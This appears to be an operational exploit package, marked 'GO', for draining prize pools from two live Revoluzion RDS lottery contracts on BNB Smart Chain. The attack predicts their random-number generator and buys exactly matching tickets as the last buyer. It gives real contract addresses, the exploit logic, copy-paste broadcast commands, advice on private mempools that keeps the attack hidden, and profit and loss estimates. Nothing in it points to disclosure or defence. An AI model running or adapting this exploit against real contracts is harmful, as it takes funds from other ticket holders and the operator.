# EX-410 Revoluzion RDS — guarded execution package (BSC chain id 56)

**Verdict: GO — `maturity_gated`.** Runnable one-shot after a **1-day (86,400 s)** lottery window. Live pin **142,311,845** (2026-12-30T05:28:51Z). Expected all-in net **≈ $12.34** from the ETH treasury (gross pool net **$13.41** before bridge/exit costs), **min capital ≈ $7.63** (< $500).

Everything is **dry-run by default**. No transaction is signed or broadcast unless `--broadcast` **AND** `CONFIRM_BROADCAST=YES` **AND** `PRIVATE_KEY` are supplied through env. Keys/private URLs are never stored in files or printed (except the derived public signer address).

## Live targets (verified code hashes at pin 142,311,845)

| Role | Address | Runtime codehash | State at pin |
|---|---|---|---|
| `RevoluzionRDS` BUSD | `0xD4D1966740Dce06C0d1ca5C542e134BFB14062c8` | `0x2d669da8e51be24bd3b64a482f297324a953e07a484f2f4becd6e65a27186c94` | 18,980 B; round 9 `Open`/expired; 3 tickets; `amountCollected=11.572160274921458101 BUSD`; pool **12.017873679796658107 BUSD**; ticket id 17; duration 86,400 s; treasury 10%; discount divisor 500 |
| `RandomNumberGenerator` BUSD | `0x43dA1e5efb255e6323Ba2C17F57304A434d25071` | `0xf19185642d77a25a7416b54c1129449a0bcbdc493209cf3beac6b47da94ac9ee` | `keyHash=0x1909f7d3020a2dbdcce0b3fe7fb6df3be5261950f463f6831d859a7ea367f05f`; public `getRandomNumber` |
| `RevoluzionRDS` USDT | `0x2e1C15023B53B2e9C3d22ee7f3AB4Fa33a10d369` | `0x95b346a2dedb6431865dd36f135c571f942901bf317f76604d4e65c1c1853ffc` | 23,191 B; round 4 `Open`/expired; 0 tickets; `amountCollected=4.7574054 USDT`; pool **4.757405400000000001 USDT**; ticket id 51; duration 86,400 s; treasury 1%; discount divisor 1000 |
| `RandomNumberGenerator` USDT | `0x35133F6cC40c9A0eEA87DA2B170b10C5E7e919ff` | `0x5c546496b92e41cb48cb87c7a6f2de190eb5d7c4ca0d98a94df7b3e2dd7a7014` | `keyHash=0xb8e5ee154332fbef1fc309ba324eecdfe4df42100d3d589b548a799f7b263481` |
| BUSD (18 dec) | `0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56` | `0xd2417b9d5d4dab7c4b4aeeb9913a3e3e8d25c1a426849a8abdb5575d96e5dfcd` | canonical BSC BUSD |
| USDT (18 dec) | `0x55d398326f99059fF775485246999027B3197955` | `0x97a48aa4c129657440dafdacd4c836389734d28cc4a0ca7403e68da660a74a59` | canonical BSC Binance-Peg USDT |

Owner/operator/treasury: `0x57b230D64e41dbF808b5b253e3366C47FBeb9cae` (owner/operator), treasury `0x9C48405d8E4d107c9DC033993d18D60F67380ca1`.

Explorer links: `https://bscscan.com/address/0xD4D1966740Dce06C0d1ca5C542e134BFB14062c8` · `…/0x2e1C15023B53B2e9C3d22ee7f3AB4Fa33a10d369` · `…/0x43dA1e5efb255e6323Ba2C17F57304A434d25071` · `…/0x35133F6cC40c9A0eEA87DA2B170b10C5E7e919ff`

## Exploit summary (fork-verified at pin)

`_closeLottery` seeds `RandomNumberGenerator.getRandomNumber(keccak256(idLottery, currentTicketId))`; `randomResult = 1,000,000 + (keccak256(keyHash, seed) % 1,000,000)`, computable before close. Both rounds are expired `Open`; `userInitiateLotteryFinalize` is permissionless.

1. `OP=kickoff`: finalize BUSD round 9 (final 1,598,257, rolls 90% = 10.414944247429312287 BUSD into round 10; opens 86,400 s round) and USDT round 4 (final 1,753,496, rolls 99% = 4.709831346 USDT into round 5).
2. `OP=buy` (before `endTime`): for BUSD round 10 with ticket id 17→23, predicted final **1,215,116**; buy 6 bracket-covering tickets `[1000026,1000216,1006116,1025116,1315116,1215116]` costing **5.94 BUSD** (ids 17–22). For USDT round 5 with ticket id 51→57, predicted final **1,222,698**; buy `[1000008,1000798,1003698,1032698,1322698,1222698]` costing **0.597 USDT** (ids 51–56). **You must be the last buyer in both rounds**; any later ticket changes `currentTicketId` and invalidates the prediction.
3. Wait until `block.timestamp > endTime` (`endTime = kickoff_timestamp + 86,400`).
4. `OP=finalize`: call `userInitiateLotteryFinalize(10)` and `(5)`; requires `currentTicketId == 23 / 57` (aborts otherwise). Payouts: gross 14.719449822686381056 BUSD and 5.25376303254 USDT.
5. `OP=claim`: claim all 6 brackets `[17..22]` and `[51..56]` with brackets `[0..5]`.

Fork result (pin 142,311,845; `../evidence/fork/fork_test.log`):
- BUSD net **+8.779449822686381056 BUSD**; USDT net **+4.65676303254 USDT**; total gross net **$13.4129** at live prices.
- All-in from ETH treasury: inbound 0.0045 ETH → 0.015192685399490708 BNB (LI.FI/Relay; L1 gas 0.000357047623008 ETH), swap to tickets (0.014257330167797074 BNB), BSC gas ~6.81M × 0.05 gwei = 0.00034037975 BNB, exit BUSD via LI.FI LayerSwap and USDT via LI.FI Near Intents → **0.012532633744710548 ETH** + residual BNB 0.000594975 BNB. Costs ≈ **$1.07**; **expected net ≈ $12.34** (realized-ETH-only excluding residual BNB dust = $12.06). **Min capital ≈ $7.63** (0.0045 ETH + L1 gas).

## Commands (copy-pasteable; env names only)

```bash
cd execution-campaign/reports/EX-410-revoluzion-rds-predictable-rng/broadcast
chmod +x run.sh submit.sh

# 1) DRY-RUN (default; no key needed): full fork simulation at pin 142311845
RPC_URL="https://bsc-rpc.publicnode.com" ./run.sh
# expected logs: sim_predicted_BUSD_final: 1215116 / sim_predicted_USDT_final: 1222698
#                sim_busd_net_profit: 8779449822686381056 / sim_usdt_net_profit: 4656763032540000000

# Optional stage preflight without broadcasting:
RPC_URL="https://bsc-rpc.publicnode.com" OP=kickoff ./run.sh

# 2) FUND: from ETH treasury bridge ~0.0045 ETH to BSC BNB, swap ~0.0142573 BNB into
#    5.94 BUSD + 0.597 USDT on PancakeSwap V2 (Router 0x10ED43C718714eb63dA57B78B54704E256024E;
#    amounts in ../evidence/dex_exit_liquidity.json), keep ~0.00035 BNB for gas.

# 3) BROADCAST (keys only via env; never store in files/history):
export RPC_URL="https://bsc-rpc.publicnode.com"
export PRIVATE_RPC_URL="https://privacy.bsc-rpc.com"   # optional BSC private mempool
export PRIVATE_KEY="<your 0x key>"
export CONFIRM_BROADCAST="YES"

OP=kickoff  ./run.sh --broadcast     # T0: finalizes rounds 9 & 4, opens round 10 & 5 (86,400 s)
# wait until near endTime, then buy as the LAST buyer:
OP=buy      ./run.sh --broadcast     # computes prediction from live ticketId+6; buys 6+6 tickets
# after block.timestamp > kickoff_timestamp + 86400:
OP=finalize ./run.sh --broadcast     # asserts ticketId==23/57; draws 1,215,116 / 1,222,698
OP=claim    ./run.sh --broadcast     # claims brackets 0..5 on both rounds

unset PRIVATE_KEY CONFIRM_BROADCAST PRIVATE_RPC_URL
```

`submit.sh` can send individual entries in `unsigned_txs.json` (`INDEX=0..9 ./submit.sh` dry-run; add `--broadcast` with the same env guards). It is an audit/alternative path; `run.sh` is recommended because it enforces the state gates.

## Preflight / abort conditions (enforced by run.sh + Solidity script)

- Chain id must be 56; no key-bearing RPC URLs accepted.
- Runtime codehash of all four target contracts must equal the pin values above.
- `keyHash`, `lotteryToken`, `randomGenerator` must equal pin values (owner can change `keyHash` on the RNG only via owner key; abort if changed).
- `OP=kickoff` requires BUSD pool = `12017873679796658107` wei, USDT pool = `4757405400000000001` wei, rounds 9/4 `Open` and expired (`block.timestamp > endTime`), else abort (already exploited/drained).
- `OP=buy` requires rounds 10/5 `Open`, not ended, sender BUSD ≥ 5.94 and USDT ≥ 0.597.
- `OP=finalize` requires `currentTicketId() == 23` (BUSD) and `57` (USDT); if a competitor bought after you, abort (your tickets are already sunk; see rollback).
- `OP=claim` requires rounds 10/5 status `Claimable` and `finalNumber` exactly `1215116` / `1222698`.
- Every stage checks `block.chainid == 56`.

## Private mempool / ordering

BSC has a public P2P mempool and MEV builders. Use a keyless private RPC via `PRIVATE_RPC_URL`:
- 48Club Privacy RPC (public): `https://privacy.bsc-rpc.com`; builder private submission `eth_sendPrivateTransaction` to `https://puissant-builder.48.club/` with the signed raw tx.
- PancakeSwap MEV Guard: `https://bscrpc.pancakeswap.finance` (private submission).
- bloXroute Protect BSC: `https://bsc.rpc.blxrbdn.com` (or Cloud API `bsc_private_tx` with your own key).
Set `PRIVATE_RPC_URL` and run the same `run.sh --broadcast` commands. **Last-buyer risk is the primary execution risk**: buy tickets as close to `endTime` as practical (e.g., final 1–2 blocks) privately, then send `OP=finalize` immediately after `endTime`. Do not advertise the predicted numbers before the round closes.

## Rollback / exit plan

- No on-chain rollback. If you fund BSC and abandon before kickoff: swap BUSD/USDT back to BNB and bridge back (live exit route in `../evidence/bridge_quotes.json`; round-trip fees ≈ $0.35 + gas, residual BNB dust ~$0.27).
- If `OP=buy` succeeds but a competitor changes `currentTicketId` before `endTime`: your tickets will not match the drawn number. Do not call finalize from a script relying on prediction; optionally call permissionless `userInitiateLotteryFinalize` after expiry if nobody else does (someone must, to make rounds claimable) and check whether any of your tickets happen to hit a lower bracket; otherwise write off ticket cost **≤ 5.94 BUSD + 0.597 USDT ≈ $6.58** + gas/bridge (~$1.0) = **worst-case loss ≈ $7.6** (plus any unused BNB recoverable). If you funded only needed stablecoins, loss is bounded.
- If only one leg succeeds, the other remains independent (separate RDS contracts); finish or abandon each separately.
- After claim, swap BUSD/USDT to ETH via the quoted LI.FI routes (or keep stablecoins if that is cheaper for you); no approvals left beyond the BUSD/USDT allowances to the two RDS contracts (max allowance; revoke if desired).
